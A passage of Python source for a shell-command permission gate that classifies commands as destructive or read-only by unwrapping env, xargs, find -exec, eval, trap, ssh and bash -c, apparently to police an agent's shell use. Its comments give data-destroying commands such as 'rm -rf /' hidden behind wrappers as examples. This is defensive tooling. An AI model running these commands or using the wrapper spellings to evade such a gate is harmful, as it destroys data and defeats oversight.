    elif head in settings.inline_by_nature and head not in OPAQUE_INLINE_PROGRAMS:
        payload_texts = _inline_by_nature_payload(argv)
    elif head == "trap":
        payload_texts = _trap_payload(argv)

    if head in WRAPPER_INLINE_COMMAND_FLAGS:
        payload_texts = _flag_values(list(argv[1:]), WRAPPER_INLINE_COMMAND_FLAGS[head])
        inline = inline or bool(payload_texts)

    remote = _remote_command(argv)
    if remote is not None:
        tokens, shell_joined = remote
        if tokens and shell_joined:
            payload_texts = [*payload_texts, " ".join(tokens)]
        elif tokens:
            payload_argvs = [*payload_argvs, tokens]
        inline = True

    for payload in payload_argvs:
        # CR-06 (it4): a lifted payload is a command line like any other, so the wrappers in front of it
        # (`find -exec env rm …`, `xargs nice rm …`) are peeled to the command they run.
        payload_program = ""
        payload_cwd = cwd
        payload_redirect = env_redirect
        peeled_payload, payload_assignments, payload_directories = _peel(
            [_basename(payload[0]), *payload[1:]], settings
        )
        if peeled_payload and len(peeled_payload) < len(payload):
            payload, payload_program = peeled_payload, peeled_payload[0]
            payload_redirect = payload_redirect or _assignments_redirect(payload_assignments, settings)
            payload_cdpath = _assigned_cdpath([], payload_assignments)
            if payload_cdpath is not None:
                payload_cwd = cwd.copy()
                payload_cwd.cdpath = payload_cdpath
            if payload_directories:
                payload_cwd = payload_cwd.copy()
                for directory in payload_directories:
                    if directory.startswith("-"):
                        payload_cwd.unresolvable = True
                    else:
                        _apply_cd(payload_cwd, ["cd", directory])
        segment, more, _, _ = _build(
            payload, settings, [], payload_cwd, program=payload_program, env_redirect=payload_redirect
        )
        if segment is not None:
            extras.append(segment)
        extras.extend(more)
    for payload_text in payload_texts:
        # `eval 'cd /'` runs in THIS shell, so its directory change outlives the payload (CR-54 it4). So does a
        # `trap` action, whenever the signal, DEBUG, ERR or RETURN fires: the directory is unknown from here on (CR-57 it5).
        if head == "trap" and _text_changes_directory(payload_text):
            cwd.unresolvable = True
        payload_cwd = cwd if head == "eval" else cwd.copy()
        payload_cwd.env_redirect = payload_cwd.env_redirect or env_redirect
        # CR-01 / WR-54: the shell that runs the payload joins its continuations (and drops its comments).
        inner_segments, _ = _classify_command_text(payload_text, settings, payload_cwd)
        extras.extend(inner_segments)

    host = _make_segment(
        signature,
        tuple(argv),
        settings,
        redirect_targets,
        cwd=cwd,
        inline=inline,
        payload_lifted=bool(payload_argvs or payload_texts),
        force_destructive=force_destructive,
        force_read_only=force_read_only,
        program=program,
        env_redirect=env_redirect,
    )
    return host, extras, [], head


PURE_WRAPPER_MAX_WORDS = 64
"""How many words of a pure wrapper's argument list are tried as the start of a command."""


def _wrapped_command_segments(
    argv: list[str], settings: GateSettings, cwd: _Cwd, env_redirect: bool
) -> list[ShellSegment]:
    """WR-02 / WR-51 (it5): the dangerous commands a pure wrapper (:data:`PURE_EXEC_WRAPPERS`) may run.

    The wrapper's own option grammar is not modelled, so no option is skipped: every later word is read as the
    start of a command, and what comes out is kept only when it is destructive, writes, runs inline code, pipes
    into a shell or redirects what runs. ``strace -c ls`` yields nothing (the wrapper stays an ordinary unfamiliar
    command); ``taskset -c 0 rm -rf /etc/x`` yields the ``rm -rf``. A word holding blanks is a command STRING
    (``sg users -c 'rm -rf x'``) and is read as shell text; a string that does not parse is left alone, since
    that is also what an option value such as ``faketime '2020-01-01 10:00:00'`` looks like."""
    found: list[ShellSegment] = []
    for position in range(1, min(len(argv), PURE_WRAPPER_MAX_WORDS)):
        word = argv[position]
        if not word or word.startswith("-") or _basename(word) in PURE_EXEC_WRAPPERS:
            continue  # a later wrapper's own words are tried from the outer list
        if any(blank in word for blank in " \t\n"):
            segments, _ = _classify_command_text(word, settings, cwd.copy())
            segments = [segment for segment in segments if segment.signature != UNPARSED_SHELL_SIGNATURE]
        else:
            peeled, assignments, _ = _peel([_basename(word), *argv[position + 1:]], settings)
            if not peeled or _basename(peeled[0]) in PURE_EXEC_WRAPPERS:
                continue
            host, more, _, _ = _build(
                peeled, settings, [], cwd,
                env_redirect=env_redirect or _assignments_redirect(assignments, settings),
            )
            segments = ([host] if host is not None else []) + more
        found.extend(
            segment for segment in segments
            if segment.destructive or segment.write_targets or segment.inline_interpreter
            or segment.pipe_to_shell or segment.env_redirect
        )
    return found


def _make_segment(
    signature: str,
    argv: tuple[str, ...],
    settings: GateSettings,
    redirect_targets: list[str],
    *,
    cwd: _Cwd | None = None,
    inline: bool = False,
    payload_lifted: bool = False,
    force_destructive: bool = False,
    force_read_only: bool = False,
    program: str = "",
    env_redirect: bool = False,
) -> ShellSegment:
    """Assemble the segment: destructive/read-only verdict plus step 8's write targets.

    ``env_redirect`` is the inline-assignment fact; the shell sequence's carried one
    (:attr:`_Cwd.env_redirect`) is OR'd in here, so the segment records one fact (D-27, D-55).

    ``force_destructive`` / ``force_read_only`` are for facts that cannot be read off a signature
    set because the signature is built from the command's own arguments — ``git config
    core.hooksPath`` is destructive and ``git config --get x`` is read-only, and neither key can be
    enumerated in advance.
    """
    env_redirect = env_redirect or bool(cwd is not None and cwd.env_redirect)
    written = list(redirect_targets) + _write_targets(signature, argv, settings)
    resolved = [_resolve_target(cwd or _Cwd(), target) for target in written]
    targets = [target for target, _ in resolved]
    # A BARE command name in the destructive set condemns every spelling of it: `docker` is
    # there, so `docker exec …` and `docker run …` are destructive too (finding R9 — the
    # subcommand key made them merely unfamiliar, and therefore grantable). A flagged entry like
    # `rm -rf` says nothing about plain `rm`, which is the point of critic finding 12.
    destructive = (
        force_destructive
        or signature == UNPARSED_SHELL_SIGNATURE
        or signature in settings.destructive_signatures
        or signature.split(" ", 1)[0] in settings.destructive_signatures
        or _dotted_variant(signature.split(" ", 1)[0]) in settings.destructive_signatures
    )
    read_only = (
        (force_read_only or signature in settings.read_only_signatures)
        and not destructive
        and not payload_lifted
        and not inline
        and not env_redirect
    )
    # Owner ruling 2026-09-11: `auto` allows a destructive verb whose danger is entirely its
    # target when every target lands inside the project. Resolved through the same `cd` tracking
    # the write targets use, and kept in its OWN fields — `rm` does not write its operands, it
    # deletes them, and folding the two together would change what `guarded` asks about.
    operands = destructive_targets(signature, argv, settings) if destructive else None
    scoped_targets: tuple[str, ...] = ()
    scoped_unresolvable = False
    if operands is not None:
        resolved_operands = [_resolve_target(cwd or _Cwd(), target) for target in operands]
        scoped_targets = tuple(target for target, _ in resolved_operands)
        scoped_unresolvable = (
            not scoped_targets
            or any(unresolvable for _, unresolvable in resolved_operands)
            or any(
                any(bad in target for bad in UNRESOLVABLE_TARGET_CHARS)
                for target in scoped_targets
            )
        )
    resolved_removals = [_resolve_target(cwd or _Cwd(), t) for t in removal_operands(signature, argv)]
    return ShellSegment(
        signature=signature,
        argv=argv,
        read_only=read_only,
        destructive=destructive,
        inline_interpreter=inline,
        write_targets=tuple(targets),
        unresolvable_write=any(unresolvable for _, unresolvable in resolved) or any(
            any(bad in target for bad in UNRESOLVABLE_TARGET_CHARS) for target in targets
        ),
        target_scoped_destructive=operands is not None,
        destructive_targets=scoped_targets,
        unresolvable_destructive=scoped_unresolvable,
        removal_targets=tuple(target for target, _ in resolved_removals),
        unresolvable_removal=any(unresolvable for _, unresolvable in resolved_removals),
        env_redirect=env_redirect,
        program=program,
    )


ENV_SPLIT_LONG = "split-string"
ENV_UNPARSED_SPLIT = UNPARSED_SHELL_SIGNATURE
"""A word standing in for an ``env -S`` string that cannot be split. It is the unparsed-shell placeholder
(destructive, ungrantable, asked about by ``auto`` too), not an unfamiliar name: an unfamiliar program
is silent in ``auto`` and the string may hold anything (WR-52)."""


def _env_split_string(rest: list[str], index: int) -> tuple[list[str], int] | None:
    """CR-53: the words ``env -S STR`` / ``--split-string[=STR]`` runs, and the index after the option.

    ``env`` re-parses STR as a command line and runs it, so ``env -S'rm -rf x'`` runs ``rm`` although
    the argv holds no ``rm`` token. The option may be a getopt prefix of the long name (``--split``,
    ``--s``) or sit last in a short cluster (``-iS'…'``); the string is attached or the next token.
    Returns None when ``rest[index]`` is not that option. A string that cannot be split gives the
    unfamiliar placeholder word, never an empty list.
    """
    token = rest[index]
    value: str | None = None
    if token.startswith("--") and len(token) > 2:
        name, equals, attached = token[2:].partition("=")
        if not name or not ENV_SPLIT_LONG.startswith(name):
            return None
        if equals:
            value = attached
    elif token.startswith("-") and len(token) > 1:
        for position, letter in enumerate(token[1:], start=1):
            if letter == "S":
                value = token[position + 1 :] or None
                break
            if letter not in "iv0":
                return None
    else:
        return None
    consumed = index + 1
    if value is None:
        if consumed >= len(rest):
            return [], consumed
        value = rest[consumed]
        consumed += 1
    words = _env_split_words(value)
    return (words if words is not None else [ENV_UNPARSED_SPLIT]), consumed


ENV_SPLIT_ESCAPES = frozenset("\\\"'$#_")
"""The escapes ``env -S`` reads that the splitter understands: ``\\_`` is a blank (WR-52), the rest are
the quoting ones. ``\\c`` (end of string), ``\\n`` and the other control escapes, and a ``${VAR}`` expansion
change what runs in ways the classifier does not follow, so a string using one is unparseable."""


ENV_SPLIT_COMMENT_RE = re.compile(r"(?:^|[ \t\r\n])#")


def _env_split_words(value: str) -> list[str] | None:
    """The words of an ``env -S`` string, or None when it uses something the classifier cannot follow."""
    if "${" in value:
        return None
    # CR-04 (it4): env treats a `#` at a word start as a comment up to the next newline (the text after it
    # runs) and `\f` / `\v` as blanks; `shlex` does neither, so a string using one reads as another command.
    if "\x0b" in value or "\x0c" in value or ENV_SPLIT_COMMENT_RE.search(value.replace("\\_", " ")):
        return None
    pairs = re.findall(r"\\(.?)", value)
    if any(second not in ENV_SPLIT_ESCAPES for second in pairs):
        return None
    try:
        return shlex.split(re.sub(r"\\(.)", lambda m: " " if m.group(1) == "_" else m.group(0), value))
    except ValueError:
        return None


ENV_LONG_VALUE_OPTIONS = ("unset", "chdir", "argv0")
ENV_SHORT_VALUE_OPTIONS = "uCaP"
ENV_SHORT_FLAGS = "iv0"


def _env_value_option(rest: list[str], index: int) -> tuple[int, str, str] | None:
    """WR-02: an ``env`` option that takes a value — (tokens used, option, value), else None.

    ``-u NAME``, ``-C DIR``, ``-a NAME``, ``-P PATH`` and their long forms ``--unset``, ``--chdir``,
    ``--argv0`` (any unique getopt prefix, ``=VALUE`` attached or the next token). A short one may sit
    last in a cluster (``-iC DIR``) or carry its value (``-CDIR``). Without this the value is read as
    the command ``env`` runs and the real command is never classified.
    """
    token = rest[index]
    if token.startswith("--") and len(token) > 2:
        name, equals, attached = token[2:].partition("=")
        option = next((f"--{long}" for long in ENV_LONG_VALUE_OPTIONS if name and long.startswith(name)), None)
        if option is None:
            return None
        if equals:
            return 1, option, attached
    elif token.startswith("-") and len(token) > 1:
        for position, letter in enumerate(token[1:], start=1):
            if letter in ENV_SHORT_VALUE_OPTIONS:
                option = f"-{letter}"
                if token[position + 1 :]:
                    return 1, option, token[position + 1 :]
                break
            if letter not in ENV_SHORT_FLAGS:
                return None
        else:
            return None
    else:
        return None
    has_value = index + 1 < len(rest)
    return (2 if has_value else 1), option, rest[index + 1] if has_value else ""


def _takes_next_value(token: str, value_flags: frozenset[str]) -> bool:
    """Does this option token consume the NEXT argument as its value (``-n 5``, ``--adjustment 5``)?

    A getopt long option may be abbreviated to any unambiguous prefix (``--adj 5``), so a ``--long`` token that
    is a prefix of a value-taking long option counts as that option (CR-05 it4). A ``--long=value`` or an
    attached short value (``-n5``) is one token and takes nothing more."""
    if token in value_flags:
        return True
    return (
        token.startswith("--") and len(token) > 2 and "=" not in token
        and any(flag.startswith(token) for flag in value_flags if flag.startswith("--"))
    )


def _wrapper_option_known(token: str, valued: frozenset[str], booleans: frozenset[str]) -> bool:
    """Is this option token in a wrapper's tables (:data:`STRICT_WRAPPER_OPTIONS`)?"""
    if token in valued or token in booleans:
        return True
    if token.startswith("--"):
        name = token.split("=", 1)[0]
        longs = [flag for flag in (*valued, *booleans) if flag.startswith("--") and len(flag) > 2]
        return len(name) > 2 and any(flag.startswith(name) for flag in longs)
    for letter in token[1:]:
        flag = f"-{letter}"
        if flag in valued:
            return True  # the rest of the cluster is its value
        if flag not in booleans:
            return False
    return True


def _peel(argv: list[str], settings: GateSettings) -> tuple[list[str], list[str], list[str]]:
    """PRD §3.2 step 4: peel wrappers down to the command they wrap.

    ``sudo`` is deliberately absent from ``wrapper_commands``: it keeps its own signature and
    is destructive before any peeling.

    Returns the peeled argv, the ``K=V`` tokens skipped at each FULLY peeled wrapper level
    (D-25), and the directories ``env -C DIR`` / ``--chdir`` moved the wrapped command to
    (WR-02). Every early return of the argv unchanged — no wrapped command, a required subcommand
    missing — carries only what levels already peeled contributed, so ``env NAME=v`` with
    nothing to run reports none and the ``env`` segment (which prints the environment) stays
    read-only (D-57).
    """
    assignments: list[str] = []
    directories: list[str] = []
    while len(argv) > 1 and _basename(argv[0]) in settings.wrapper_commands:
        head, rest = _basename(argv[0]), argv[1:]  # `nice /usr/bin/env rm`: a wrapper spelled as a path is one
        value_flags = WRAPPER_HEAD_VALUE_FLAGS.get(head, WRAPPER_VALUE_FLAGS)
        skips = WRAPPER_POSITIONAL_SKIPS.get(head, 0)
        index = 0
        level: list[str] = []
        level_directories: list[str] = []
        while index < len(rest):
            token = rest[index]
            if head == "env" and token.startswith("-"):
                split = _env_split_string(rest, index)
                if split is not None:
                    words, after = split
                    rest = [*rest[:index], *words, *rest[after:]]
                    continue
                valued = _env_value_option(rest, index)
                if valued is not None:
                    used, option, value = valued
                    if option in ("-C", "--chdir"):
                        level_directories.append(value)
                    index += used
                    continue
            if head == "env" and token == "-":
                index += 1  # env(1): a mere `-` implies `-i` (CR-03 it5)
                continue
            if ASSIGNMENT_RE.match(token):
                level.append(token)
                index += 1
                continue
            if head == "time" and token == "!":
                index += 1  # `time ! cmd` negates the pipeline; the command is what follows
                continue
            if token.startswith("-") and token != "-":
                if head in STRICT_WRAPPER_OPTIONS and not _wrapper_option_known(token, *STRICT_WRAPPER_OPTIONS[head]):
                    return [UNPARSED_SHELL_SIGNATURE], assignments, directories
                index += 2 if _takes_next_value(token, value_flags) else 1
                continue
            if skips:
                skips -= 1
                index += 1
                continue
            break
        required = WRAPPER_SUBCOMMANDS.get(head)
        if required is not None:
            if index >= len(rest) or rest[index] not in required:
                return argv, assignments, directories
            index += 1
            # the subcommand's own options (`pipx run --spec X app`) end where the command starts; one the table does
            # not know hides where that is
            while index < len(rest) and rest[index].startswith("-") and rest[index] != "-":
                if rest[index] == "--":
                    index += 1
                    break
                if head not in STRICT_WRAPPER_OPTIONS or not _wrapper_option_known(rest[index], *STRICT_WRAPPER_OPTIONS[head]):
                    return [UNPARSED_SHELL_SIGNATURE], assignments, directories
                index += 2 if _takes_next_value(rest[index], value_flags) else 1
        if index >= len(rest):
            return argv, assignments, directories
        assignments.extend(level)
        directories.extend(level_directories)
        argv = rest[index:]
    return argv, assignments, directories


def _composing_runner(
    argv: list[str], settings: GateSettings
) -> tuple[str, list[str]] | None:
    """``uv run CMD …`` → (``"uv run"``, CMD argv). See :data:`COMPOSING_RUNNERS`."""
    for runner in COMPOSING_RUNNERS:
        prefix = runner.split()
        if argv[: len(prefix)] != prefix:
            continue
        index = len(prefix)
        while index < len(argv):
            token = argv[index]
            if token.startswith("-"):
                index += 2 if token in UV_RUN_VALUE_FLAGS else 1
                continue
            break
        if index < len(argv) and argv[index] not in settings.dropped_commands:
            return runner, argv[index:]
    return None


def _find_payloads(argv: list[str]) -> tuple[list[list[str]], bool]:
    """PRD §3.2 step 5: ``find -exec/-execdir/-ok CMD … ;|+`` payloads, and ``-delete``."""
    payloads: list[list[str]] = []
    delete = False
    index = 1
    while index < len(argv):
        token = argv[index]
        if token == "-delete":
            delete = True
            index += 1
            continue
        if token in FIND_PAYLOAD_PRIMARIES:
            index += 1
            payload: list[str] = []
            while index < len(argv) and argv[index] not in FIND_PAYLOAD_TERMINATORS:
                payload.append(argv[index])
                index += 1
            index += 1
            if payload:
                payloads.append(payload)
            continue
        index += 1
    return payloads, delete


SSH_VALUE_LETTERS = "BbcDEeFIiJLlmOopPQRSWw"
SSH_BOOLEAN_LETTERS = "1246AaCfGgKkMNnqsTtVvXxYy"


def _ssh_options_end(rest: Sequence[str]) -> int | None:
    """Index of the HOST in ssh's argument list, or None when an option is not one ssh(1) documents.

    A cluster may end in an option that takes a value (``-vp 22``) or carry it attached (``-p22``)."""
    index = 0
    while index < len(rest):
        token = rest[index]
        if token == "--":
            return index + 1
        if not token.startswith("-") or token == "-":
            return index
        index += 1
        letters = token[1:]
        for position, letter in enumerate(letters):
            if letter in SSH_VALUE_LETTERS:
                if position == len(letters) - 1:
                    index += 1  # the value is the next token
                break
            if letter not in SSH_BOOLEAN_LETTERS:
                return None
    return index


def _remote_command(argv: list[str]) -> tuple[list[str], bool] | None:
    """The command ``ssh``/``docker exec`` will run elsewhere — (tokens, the remote side is a
    shell) — or None if this is neither.

    The token list is empty for a remote shell with no command (``ssh host``): still code under
    this key, just none of it visible here. See :data:`REMOTE_EXEC_COMMANDS` (finding R9).
    """
    entry = REMOTE_EXEC_COMMANDS.get(argv[0])
    if entry is None:
        return None
    prefix, value_flags, shell_joined = entry
    rest = argv[1:]
    if prefix:
        if tuple(rest[: len(prefix)]) != prefix:
            return None
        rest = rest[len(prefix):]
    if argv[0] == "ssh":
        end = _ssh_options_end(rest)
        if end is None:  # an option ssh(1) does not list: where the host is, is unknown (CR-04 it5)
            return [UNPARSED_SHELL_SIGNATURE], shell_joined
        return (rest[end + 1:] if end < len(rest) else []), shell_joined
    index = 0
    while index < len(rest):
        token = rest[index]
        if token.startswith("-") and token != "-":
            index += 2 if token in value_flags else 1
            continue
        break
    return (rest[index + 1:] if index < len(rest) else []), shell_joined


def _command_payload(argv: list[str]) -> list[str]:
    """PRD §3.2 step 5: the command a payload runner will run — its first non-option token onward.

    The rule for every member of ``settings.payload_commands`` except ``find`` (whose payload sits
    behind a primary). Options and their values are skipped per :data:`PAYLOAD_VALUE_FLAGS`, and
    the argument list GNU parallel appends after :data:`PAYLOAD_ARGUMENT_SEPARATORS` is data, not
    part of the command. Empty when the runner falls back to its default (``xargs`` → ``echo``).

    Generic on purpose (finding R9b): adding ``parallel`` to ``payload_commands`` in config has to
    be enough to lift ``parallel rm -rf {} ::: a b``, with no code change here.
    """
    value_flags = PAYLOAD_VALUE_FLAGS.get(argv[0], frozenset())
    index = 1
    while index < len(argv):
        token = argv[index]
        if token == "--":
            index += 1
            break
        if token.startswith("-") and token != "-":
            if argv[0] == "xargs":
                consumed = _xargs_option(argv, index)
                if consumed is None:
                    return [UNPARSED_SHELL_SIGNATURE]
                index += consumed
                continue
            index += 2 if _takes_next_value(token, value_flags) else 1
            continue
        break
    payload = argv[index:]
    for separator in PAYLOAD_ARGUMENT_SEPARATORS:
        if separator in payload:
            payload = payload[: payload.index(separator)]
    return payload


def _xargs_option(argv: list[str], index: int) -> int | None:
    """How many tokens the ``xargs`` option at ``argv[index]`` takes, or None if it is not one this knows."""
    token = argv[index]
    if token.startswith("--"):
        name = token.split("=", 1)[0]
        longs = [flag for flag in (*XARGS_VALUE_FLAGS, *XARGS_ATTACHED_FLAGS, *XARGS_BOOLEAN_FLAGS)
                 if flag.startswith("--") and flag.startswith(name)]
        if name in longs:
            longs = [name]
        if len(longs) != 1:
            return None
        flag = longs[0]
        if flag in XARGS_VALUE_FLAGS and "=" not in token:
            return 2 if index + 1 < len(argv) else 1
        return 1
    position = 1
    while position < len(token):
        flag = f"-{token[position]}"
        if flag in XARGS_BOOLEAN_FLAGS:
            position += 1
            continue
        if flag in XARGS_ATTACHED_FLAGS:
            return 1  # the rest of the cluster is its value
        if flag in XARGS_VALUE_FLAGS:
            if position + 1 < len(token):
                return 1  # attached value (`-n1`, `-I{}`)
            return 2 if index + 1 < len(argv) else 1
        return None
    return 1


def _inline_payloads(argv: list[str], settings: GateSettings) -> list[str]:
    """PRD §3.2 step 5: the string after ``sh -c`` / ``bash -c`` / ``zsh -c``, to recurse into."""
    flags = settings.inline_code_flags.get(argv[0], ())
    fold = argv[0] in CASE_FOLDED_FLAG_INTERPRETERS
    payloads: list[str] = []
    for index, token in enumerate(argv[1:], start=1):
        if not (_inline_flag(token, flags, fold=fold) and index + 1 < len(argv)):
            continue
        if fold:
            payloads.append(argv[index + 1])
            continue
        # CR-02 (it5): the command string is the first operand after ALL the options, not the token after `-c`
        # (`bash -c -e 'cmd'`, `bash -c -- 'cmd'`, `bash -c +e 'cmd'`, `bash -c -o pipefail 'cmd'`). Every `o`/`O`
        # letter of an option cluster takes the next argument as its name; `--rcfile`/`--init-file` take a file.
        position = index + 1 + _shell_option_values(token)
        while position < len(argv):
            option = argv[position]
            if option == "--":
                position += 1
                break
            if option and option[0] in "-+" and option not in ("-", "+"):
                position += 1 + (1 if option in SHELL_LONG_VALUE_OPTIONS else _shell_option_values(option))
                continue
            break
        if position < len(argv):
            payloads.append(argv[position])
            break  # later words are positional parameters
    return payloads


SHELL_LONG_VALUE_OPTIONS = frozenset({"--rcfile", "--init-file"})


def _shell_option_values(option: str) -> int:
    """How many of the following arguments the option cluster ``option`` consumes (``-o``/``+o``/``-O``/``+O``)."""
    if not option or option[0] not in "-+" or option.startswith("--") or option[1:2] == "":
        return 0
    return sum(1 for letter in option[1:] if letter in "oO")


def _inline_by_nature_payload(argv: list[str]) -> list[str]:
    """``eval ARGS`` → the shell text it will run (critic finding F4).

    ``eval`` takes its code as plain arguments and joins them with a space before running them,
    exactly as ``bash -c`` runs its one string — so the arguments are joined and recursed into by
    the same path. ``eval "rm -rf /"`` is an `rm -rf` segment plus the `eval`; an argument that is
    only a variable (``eval $CMD``) recurses to an unfamiliar segment, which is what ``bash -c
    "$CMD"`` already does, because neither one can be resolved without running it.
    """
    rest = argv[1:]
    if rest[:1] == ["--"]:
        rest = rest[1:]  # `eval -- CMD`: bash takes the `--` as the end of options and runs CMD (CR-05 it4)
    text = " ".join(rest).strip()
    return [text] if text else []


def _trap_payload(argv: list[str]) -> list[str]:
    """``trap 'CMD' SIGNAL…`` → CMD, the shell text that runs when the signal arrives (CR-05, WR-55).

    The first operand after the options (``-l``, ``-p``, ``--``) is the action; ``-`` resets the trap
    and an empty one ignores the signal, so neither runs anything."""
    index = 1
    while index < len(argv) and argv[index].startswith("-") and argv[index] != "-":
        index += 1
    if index >= len(argv) or argv[index] in ("", "-"):
        return []
    return [argv[index]]


def _inline_flag(token: str, flags: tuple[str, ...], *, fold: bool = False) -> str | None:
    """The inline-code flag this token carries, or None.

    Short flags cluster: ``bash -lc "rm -rf x"`` is ``bash -c`` with a login shell, and reading
    only exact matches would file it as ``bash <script>`` and never recurse into the payload.

    ``fold`` switches to the Windows shells' own matching — case-insensitive, any unambiguous
    prefix, canonical spelling returned (:data:`CASE_FOLDED_FLAG_INTERPRETERS`).
    """
    if token in flags:
        return token
    if fold:
        lowered = token.lower()
        if len(token) < 2:
            return None
        return next((flag for flag in flags if flag.lower().startswith(lowered)), None)
    if token.startswith("-") and not token.startswith("--"):
        for flag in flags:
            if len(flag) == 2 and flag[1] in token[1:]:
                return flag
    return None


def _signature(
    argv: list[str], settings: GateSettings, *, find_delete: bool = False
) -> tuple[str, bool]:
    """PRD §3.2 step 7: the grant key for a peeled command, and whether it runs inline code.

    First token, plus the subcommand for ``settings.subcommand_tools``, plus the interpreter
    mode for ``settings.interpreter_commands``, plus the canonical destructive flags for
    ``settings.destructive_flag_verbs``.
    """
    head = argv[0]
    rest = argv[1:]

    if find_delete:
        return FIND_DELETE_SIGNATURE, False

    base = head
    if head in settings.subcommand_tools:
        found = _first_subcommand(head, rest)
        if found:
            subcommand, after = found
            base = f"{head} {subcommand}"
            if subcommand in NESTED_SUBCOMMAND_GROUPS.get(head, frozenset()):
                nested = _first_subcommand(head, after)
                if nested:
                    base = f"{base} {nested[0]}"
            else:
                operation = _operation_word(base, after)
                if operation:
                    base = f"{base} {operation}"
                elif base == "git branch" and _git_branch_creates(after):
                    base = f"{base} {GIT_BRANCH_CREATE}"  # `git branch NAME [START]` makes a ref

    mutating = _mutating_form(head, rest)
    if mutating:
        return mutating, False

    if head == "sed":
        for canonical, spellings in SED_MODE_FLAGS:
            if any(
                _matches_flag(token, spellings, SED_ATTACHED_VALUE_LETTERS) for token in rest
            ):
                return f"sed {canonical}", False

    if head in settings.source_commands:
        # `source FILE` / `. FILE` runs the file's contents in THIS shell. Nothing on the command
        # line says what that is, so it is an inline interpreter keyed like `python3 <script>`
        # (critic finding F3b). The file is not read here — the classifier is pure.
        target = next((token for token in rest if not token.startswith("-")), None)
        signature = f"{SOURCE_SIGNATURE} {SCRIPT_PLACEHOLDER}" if target else SOURCE_SIGNATURE
        return signature, True

    if head in settings.inline_by_nature:
        return base, True

    if head in settings.interpreter_commands or base in settings.interpreter_commands:
        key = base if base in settings.interpreter_commands else head
        mode, inline = _interpreter_mode(key, rest, settings)
        if mode:
            return f"{key} {mode}", inline
        return key, False

    verb, _ = _destructive_verb(base, settings)
    flags = _destructive_flags(base, rest, settings)
    return verb + flags, False


GIT_BRANCH_CREATE = "--create"
GIT_BRANCH_LISTING_FLAGS = ("--list", "-l", "--contains", "--no-contains", "--merged", "--no-merged", "--points-at",
                            "--show-current")
GIT_BRANCH_VALUE_FLAGS = frozenset({"--sort", "--format", "--abbrev", "--points-at", "--contains", "--no-contains",
                                    "--merged", "--no-merged"})


def _git_branch_creates(after: list[str]) -> bool:
    """Does ``git branch ARGS`` create a branch? It does when it has a positional and no listing flag.

    git itself lists when there is no positional, or one of ``--list`` / ``--contains`` / ``--merged`` /
    ``--no-merged`` / ``--points-at`` / ``--show-current`` is given (then the positionals are patterns or commits);
    anything else with a positional is ``git branch NAME [START]`` (WR-04 / WR-54 it4)."""
    listing = False
    positionals = 0
    index = 0
    while index < len(after):
        token = after[index]
        index += 1
        if token == "--":
            positionals += len(after) - index
            break
        if token.startswith("--"):
            name = token.split("=", 1)[0]
            listing = listing or name in GIT_BRANCH_LISTING_FLAGS
            if name in GIT_BRANCH_VALUE_FLAGS and "=" not in token and index < len(after):
                # `--sort KEY`, `--format F`, `--abbrev N` always take the next token; a commit-valued flag
                # (`--contains [C]`) takes it unless it is another option
                if name in ("--sort", "--format", "--abbrev") or not after[index].startswith("-"):
                    index += 1
        elif token.startswith("-") and token != "-":
            listing = listing or "l" in token[1:]
        else:
            positionals += 1
    return positionals > 0 and not listing


def _file_compile_targets(argv: Sequence[str]) -> list[str]:
    """The file ``file -C [-m MAGIC]`` writes: ``MAGIC.mgc`` (file(1)); ``magic.mgc`` when no ``-m`` names it.

    ``-m`` takes a colon-separated list and the compiled file is named after the first entry (WR-04 it4)."""
    _, magics = _file_options(argv[1:])
    firsts = [magic.split(":", 1)[0] for magic in magics]
    return [f"{first}.mgc" for first in firsts if first] or ["magic.mgc"]


FILE_VALUE_LETTERS = "efFmP"
FILE_VALUE_LONG_OPTIONS = ("exclude", "files-from", "separator", "parameter")


def _file_options(rest: Sequence[str]) -> tuple[bool, list[str]]:
    """``file ARGS`` read the way getopt reads them → (does it compile, every ``-m`` / ``--magic-file`` value).

    file(1): a short option that takes a value may end a cluster (``-Cm FILE`` is ``-C -m FILE``) or carry it
    attached (``-Cm./x``); a long option may be abbreviated to a unique prefix (``--comp``, ``--magic``). Over-
    matching a prefix is the safe direction (CR-59 it5)."""
    compile_ = False
    magics: list[str] = []
    index = 0
    while index < len(rest):
        token = rest[index]
        index += 1
        if token == "--":
            break
        if token.startswith("--"):
            name, equals, value = token[2:].partition("=")
            if len(name) >= 2 and "compile".startswith(name):
                compile_ = True
            elif len(name) >= 2 and "magic-file".startswith(name):
                if not equals and index < len(rest):
                    value, index = rest[index], index + 1
                magics.append(value)
            elif name and not equals and any(option.startswith(name) for option in FILE_VALUE_LONG_OPTIONS):
                index += 1
            continue
        if token.startswith("-") and token != "-":
            for position, letter in enumerate(token[1:], start=1):
                if letter == "C":
                    compile_ = True
                elif letter in FILE_VALUE_LETTERS:
                    value = token[position + 1 :]
                    if not value and index < len(rest):
                        value, index = rest[index], index + 1
                    if letter == "m":
                        magics.append(value)
                    break
    return compile_, magics


def _mutating_form(head: str, rest: list[str]) -> str:
    """The distinct, non-read-only key of a read-only command's state-changing form, or ``""`` (WR-04 / WR-54 it4).

    ``file -C`` compiles a magic file to ``NAME.mgc``; ``date -s`` / ``--set`` / a positional date sets the clock;
    ``hostname NAME`` / ``-F`` sets the host name; ``ss -K`` kills sockets. The plain commands are on the read-only
    list, and a signature decides the tier, so these forms get a signature of their own."""
    flags = [token for token in rest if token.startswith("-") and token != "-"]
    if head == "file" and _file_options(rest)[0]:
        return "file -C"
    if head == "ss" and any(_matches_flag(t, ("-K", "--kill")) for t in flags):
        return "ss -K"
    if head == "hostname":
        positional = any(not t.startswith("-") for t in rest)
        if positional or any(_matches_flag(t, ("-F", "--file")) for t in flags):
            return "hostname --set"
    if head == "date" and _date_sets_the_clock(rest):
        return "date -s"
    return ""


DATE_VALUE_LETTERS = "dfr"
DATE_VALUE_OPTIONS = ("date", "file", "reference")


def _date_sets_the_clock(rest: Sequence[str]) -> bool:
    """Does ``date ARGS`` set the clock: ``-s``/``--set`` (any ``--se`` prefix), or a bare ``MMDDhhmm`` operand?

    date(1) options read the way getopt does (WR-53 it5): ``-d``, ``-f``, ``-r`` take a value (attached or the
    next token, also last in a cluster: ``-ud @0``), ``-I[FMT]`` takes its format attached and ends the cluster
    (``-Iseconds`` holds an ``s`` that is no option), ``--date``/``--file``/``--reference`` take one; ``+FORMAT``
    is a format, not a time."""
    index = 0
    while index < len(rest):
        token = rest[index]
        index += 1
        if token == "--":
            return any(not operand.startswith("+") for operand in rest[index:])
        if token.startswith("--"):
            name, equals, _ = token[2:].partition("=")
            if name and "set".startswith(name):
                return True
            if name and not equals and any(option.startswith(name) for option in DATE_VALUE_OPTIONS):
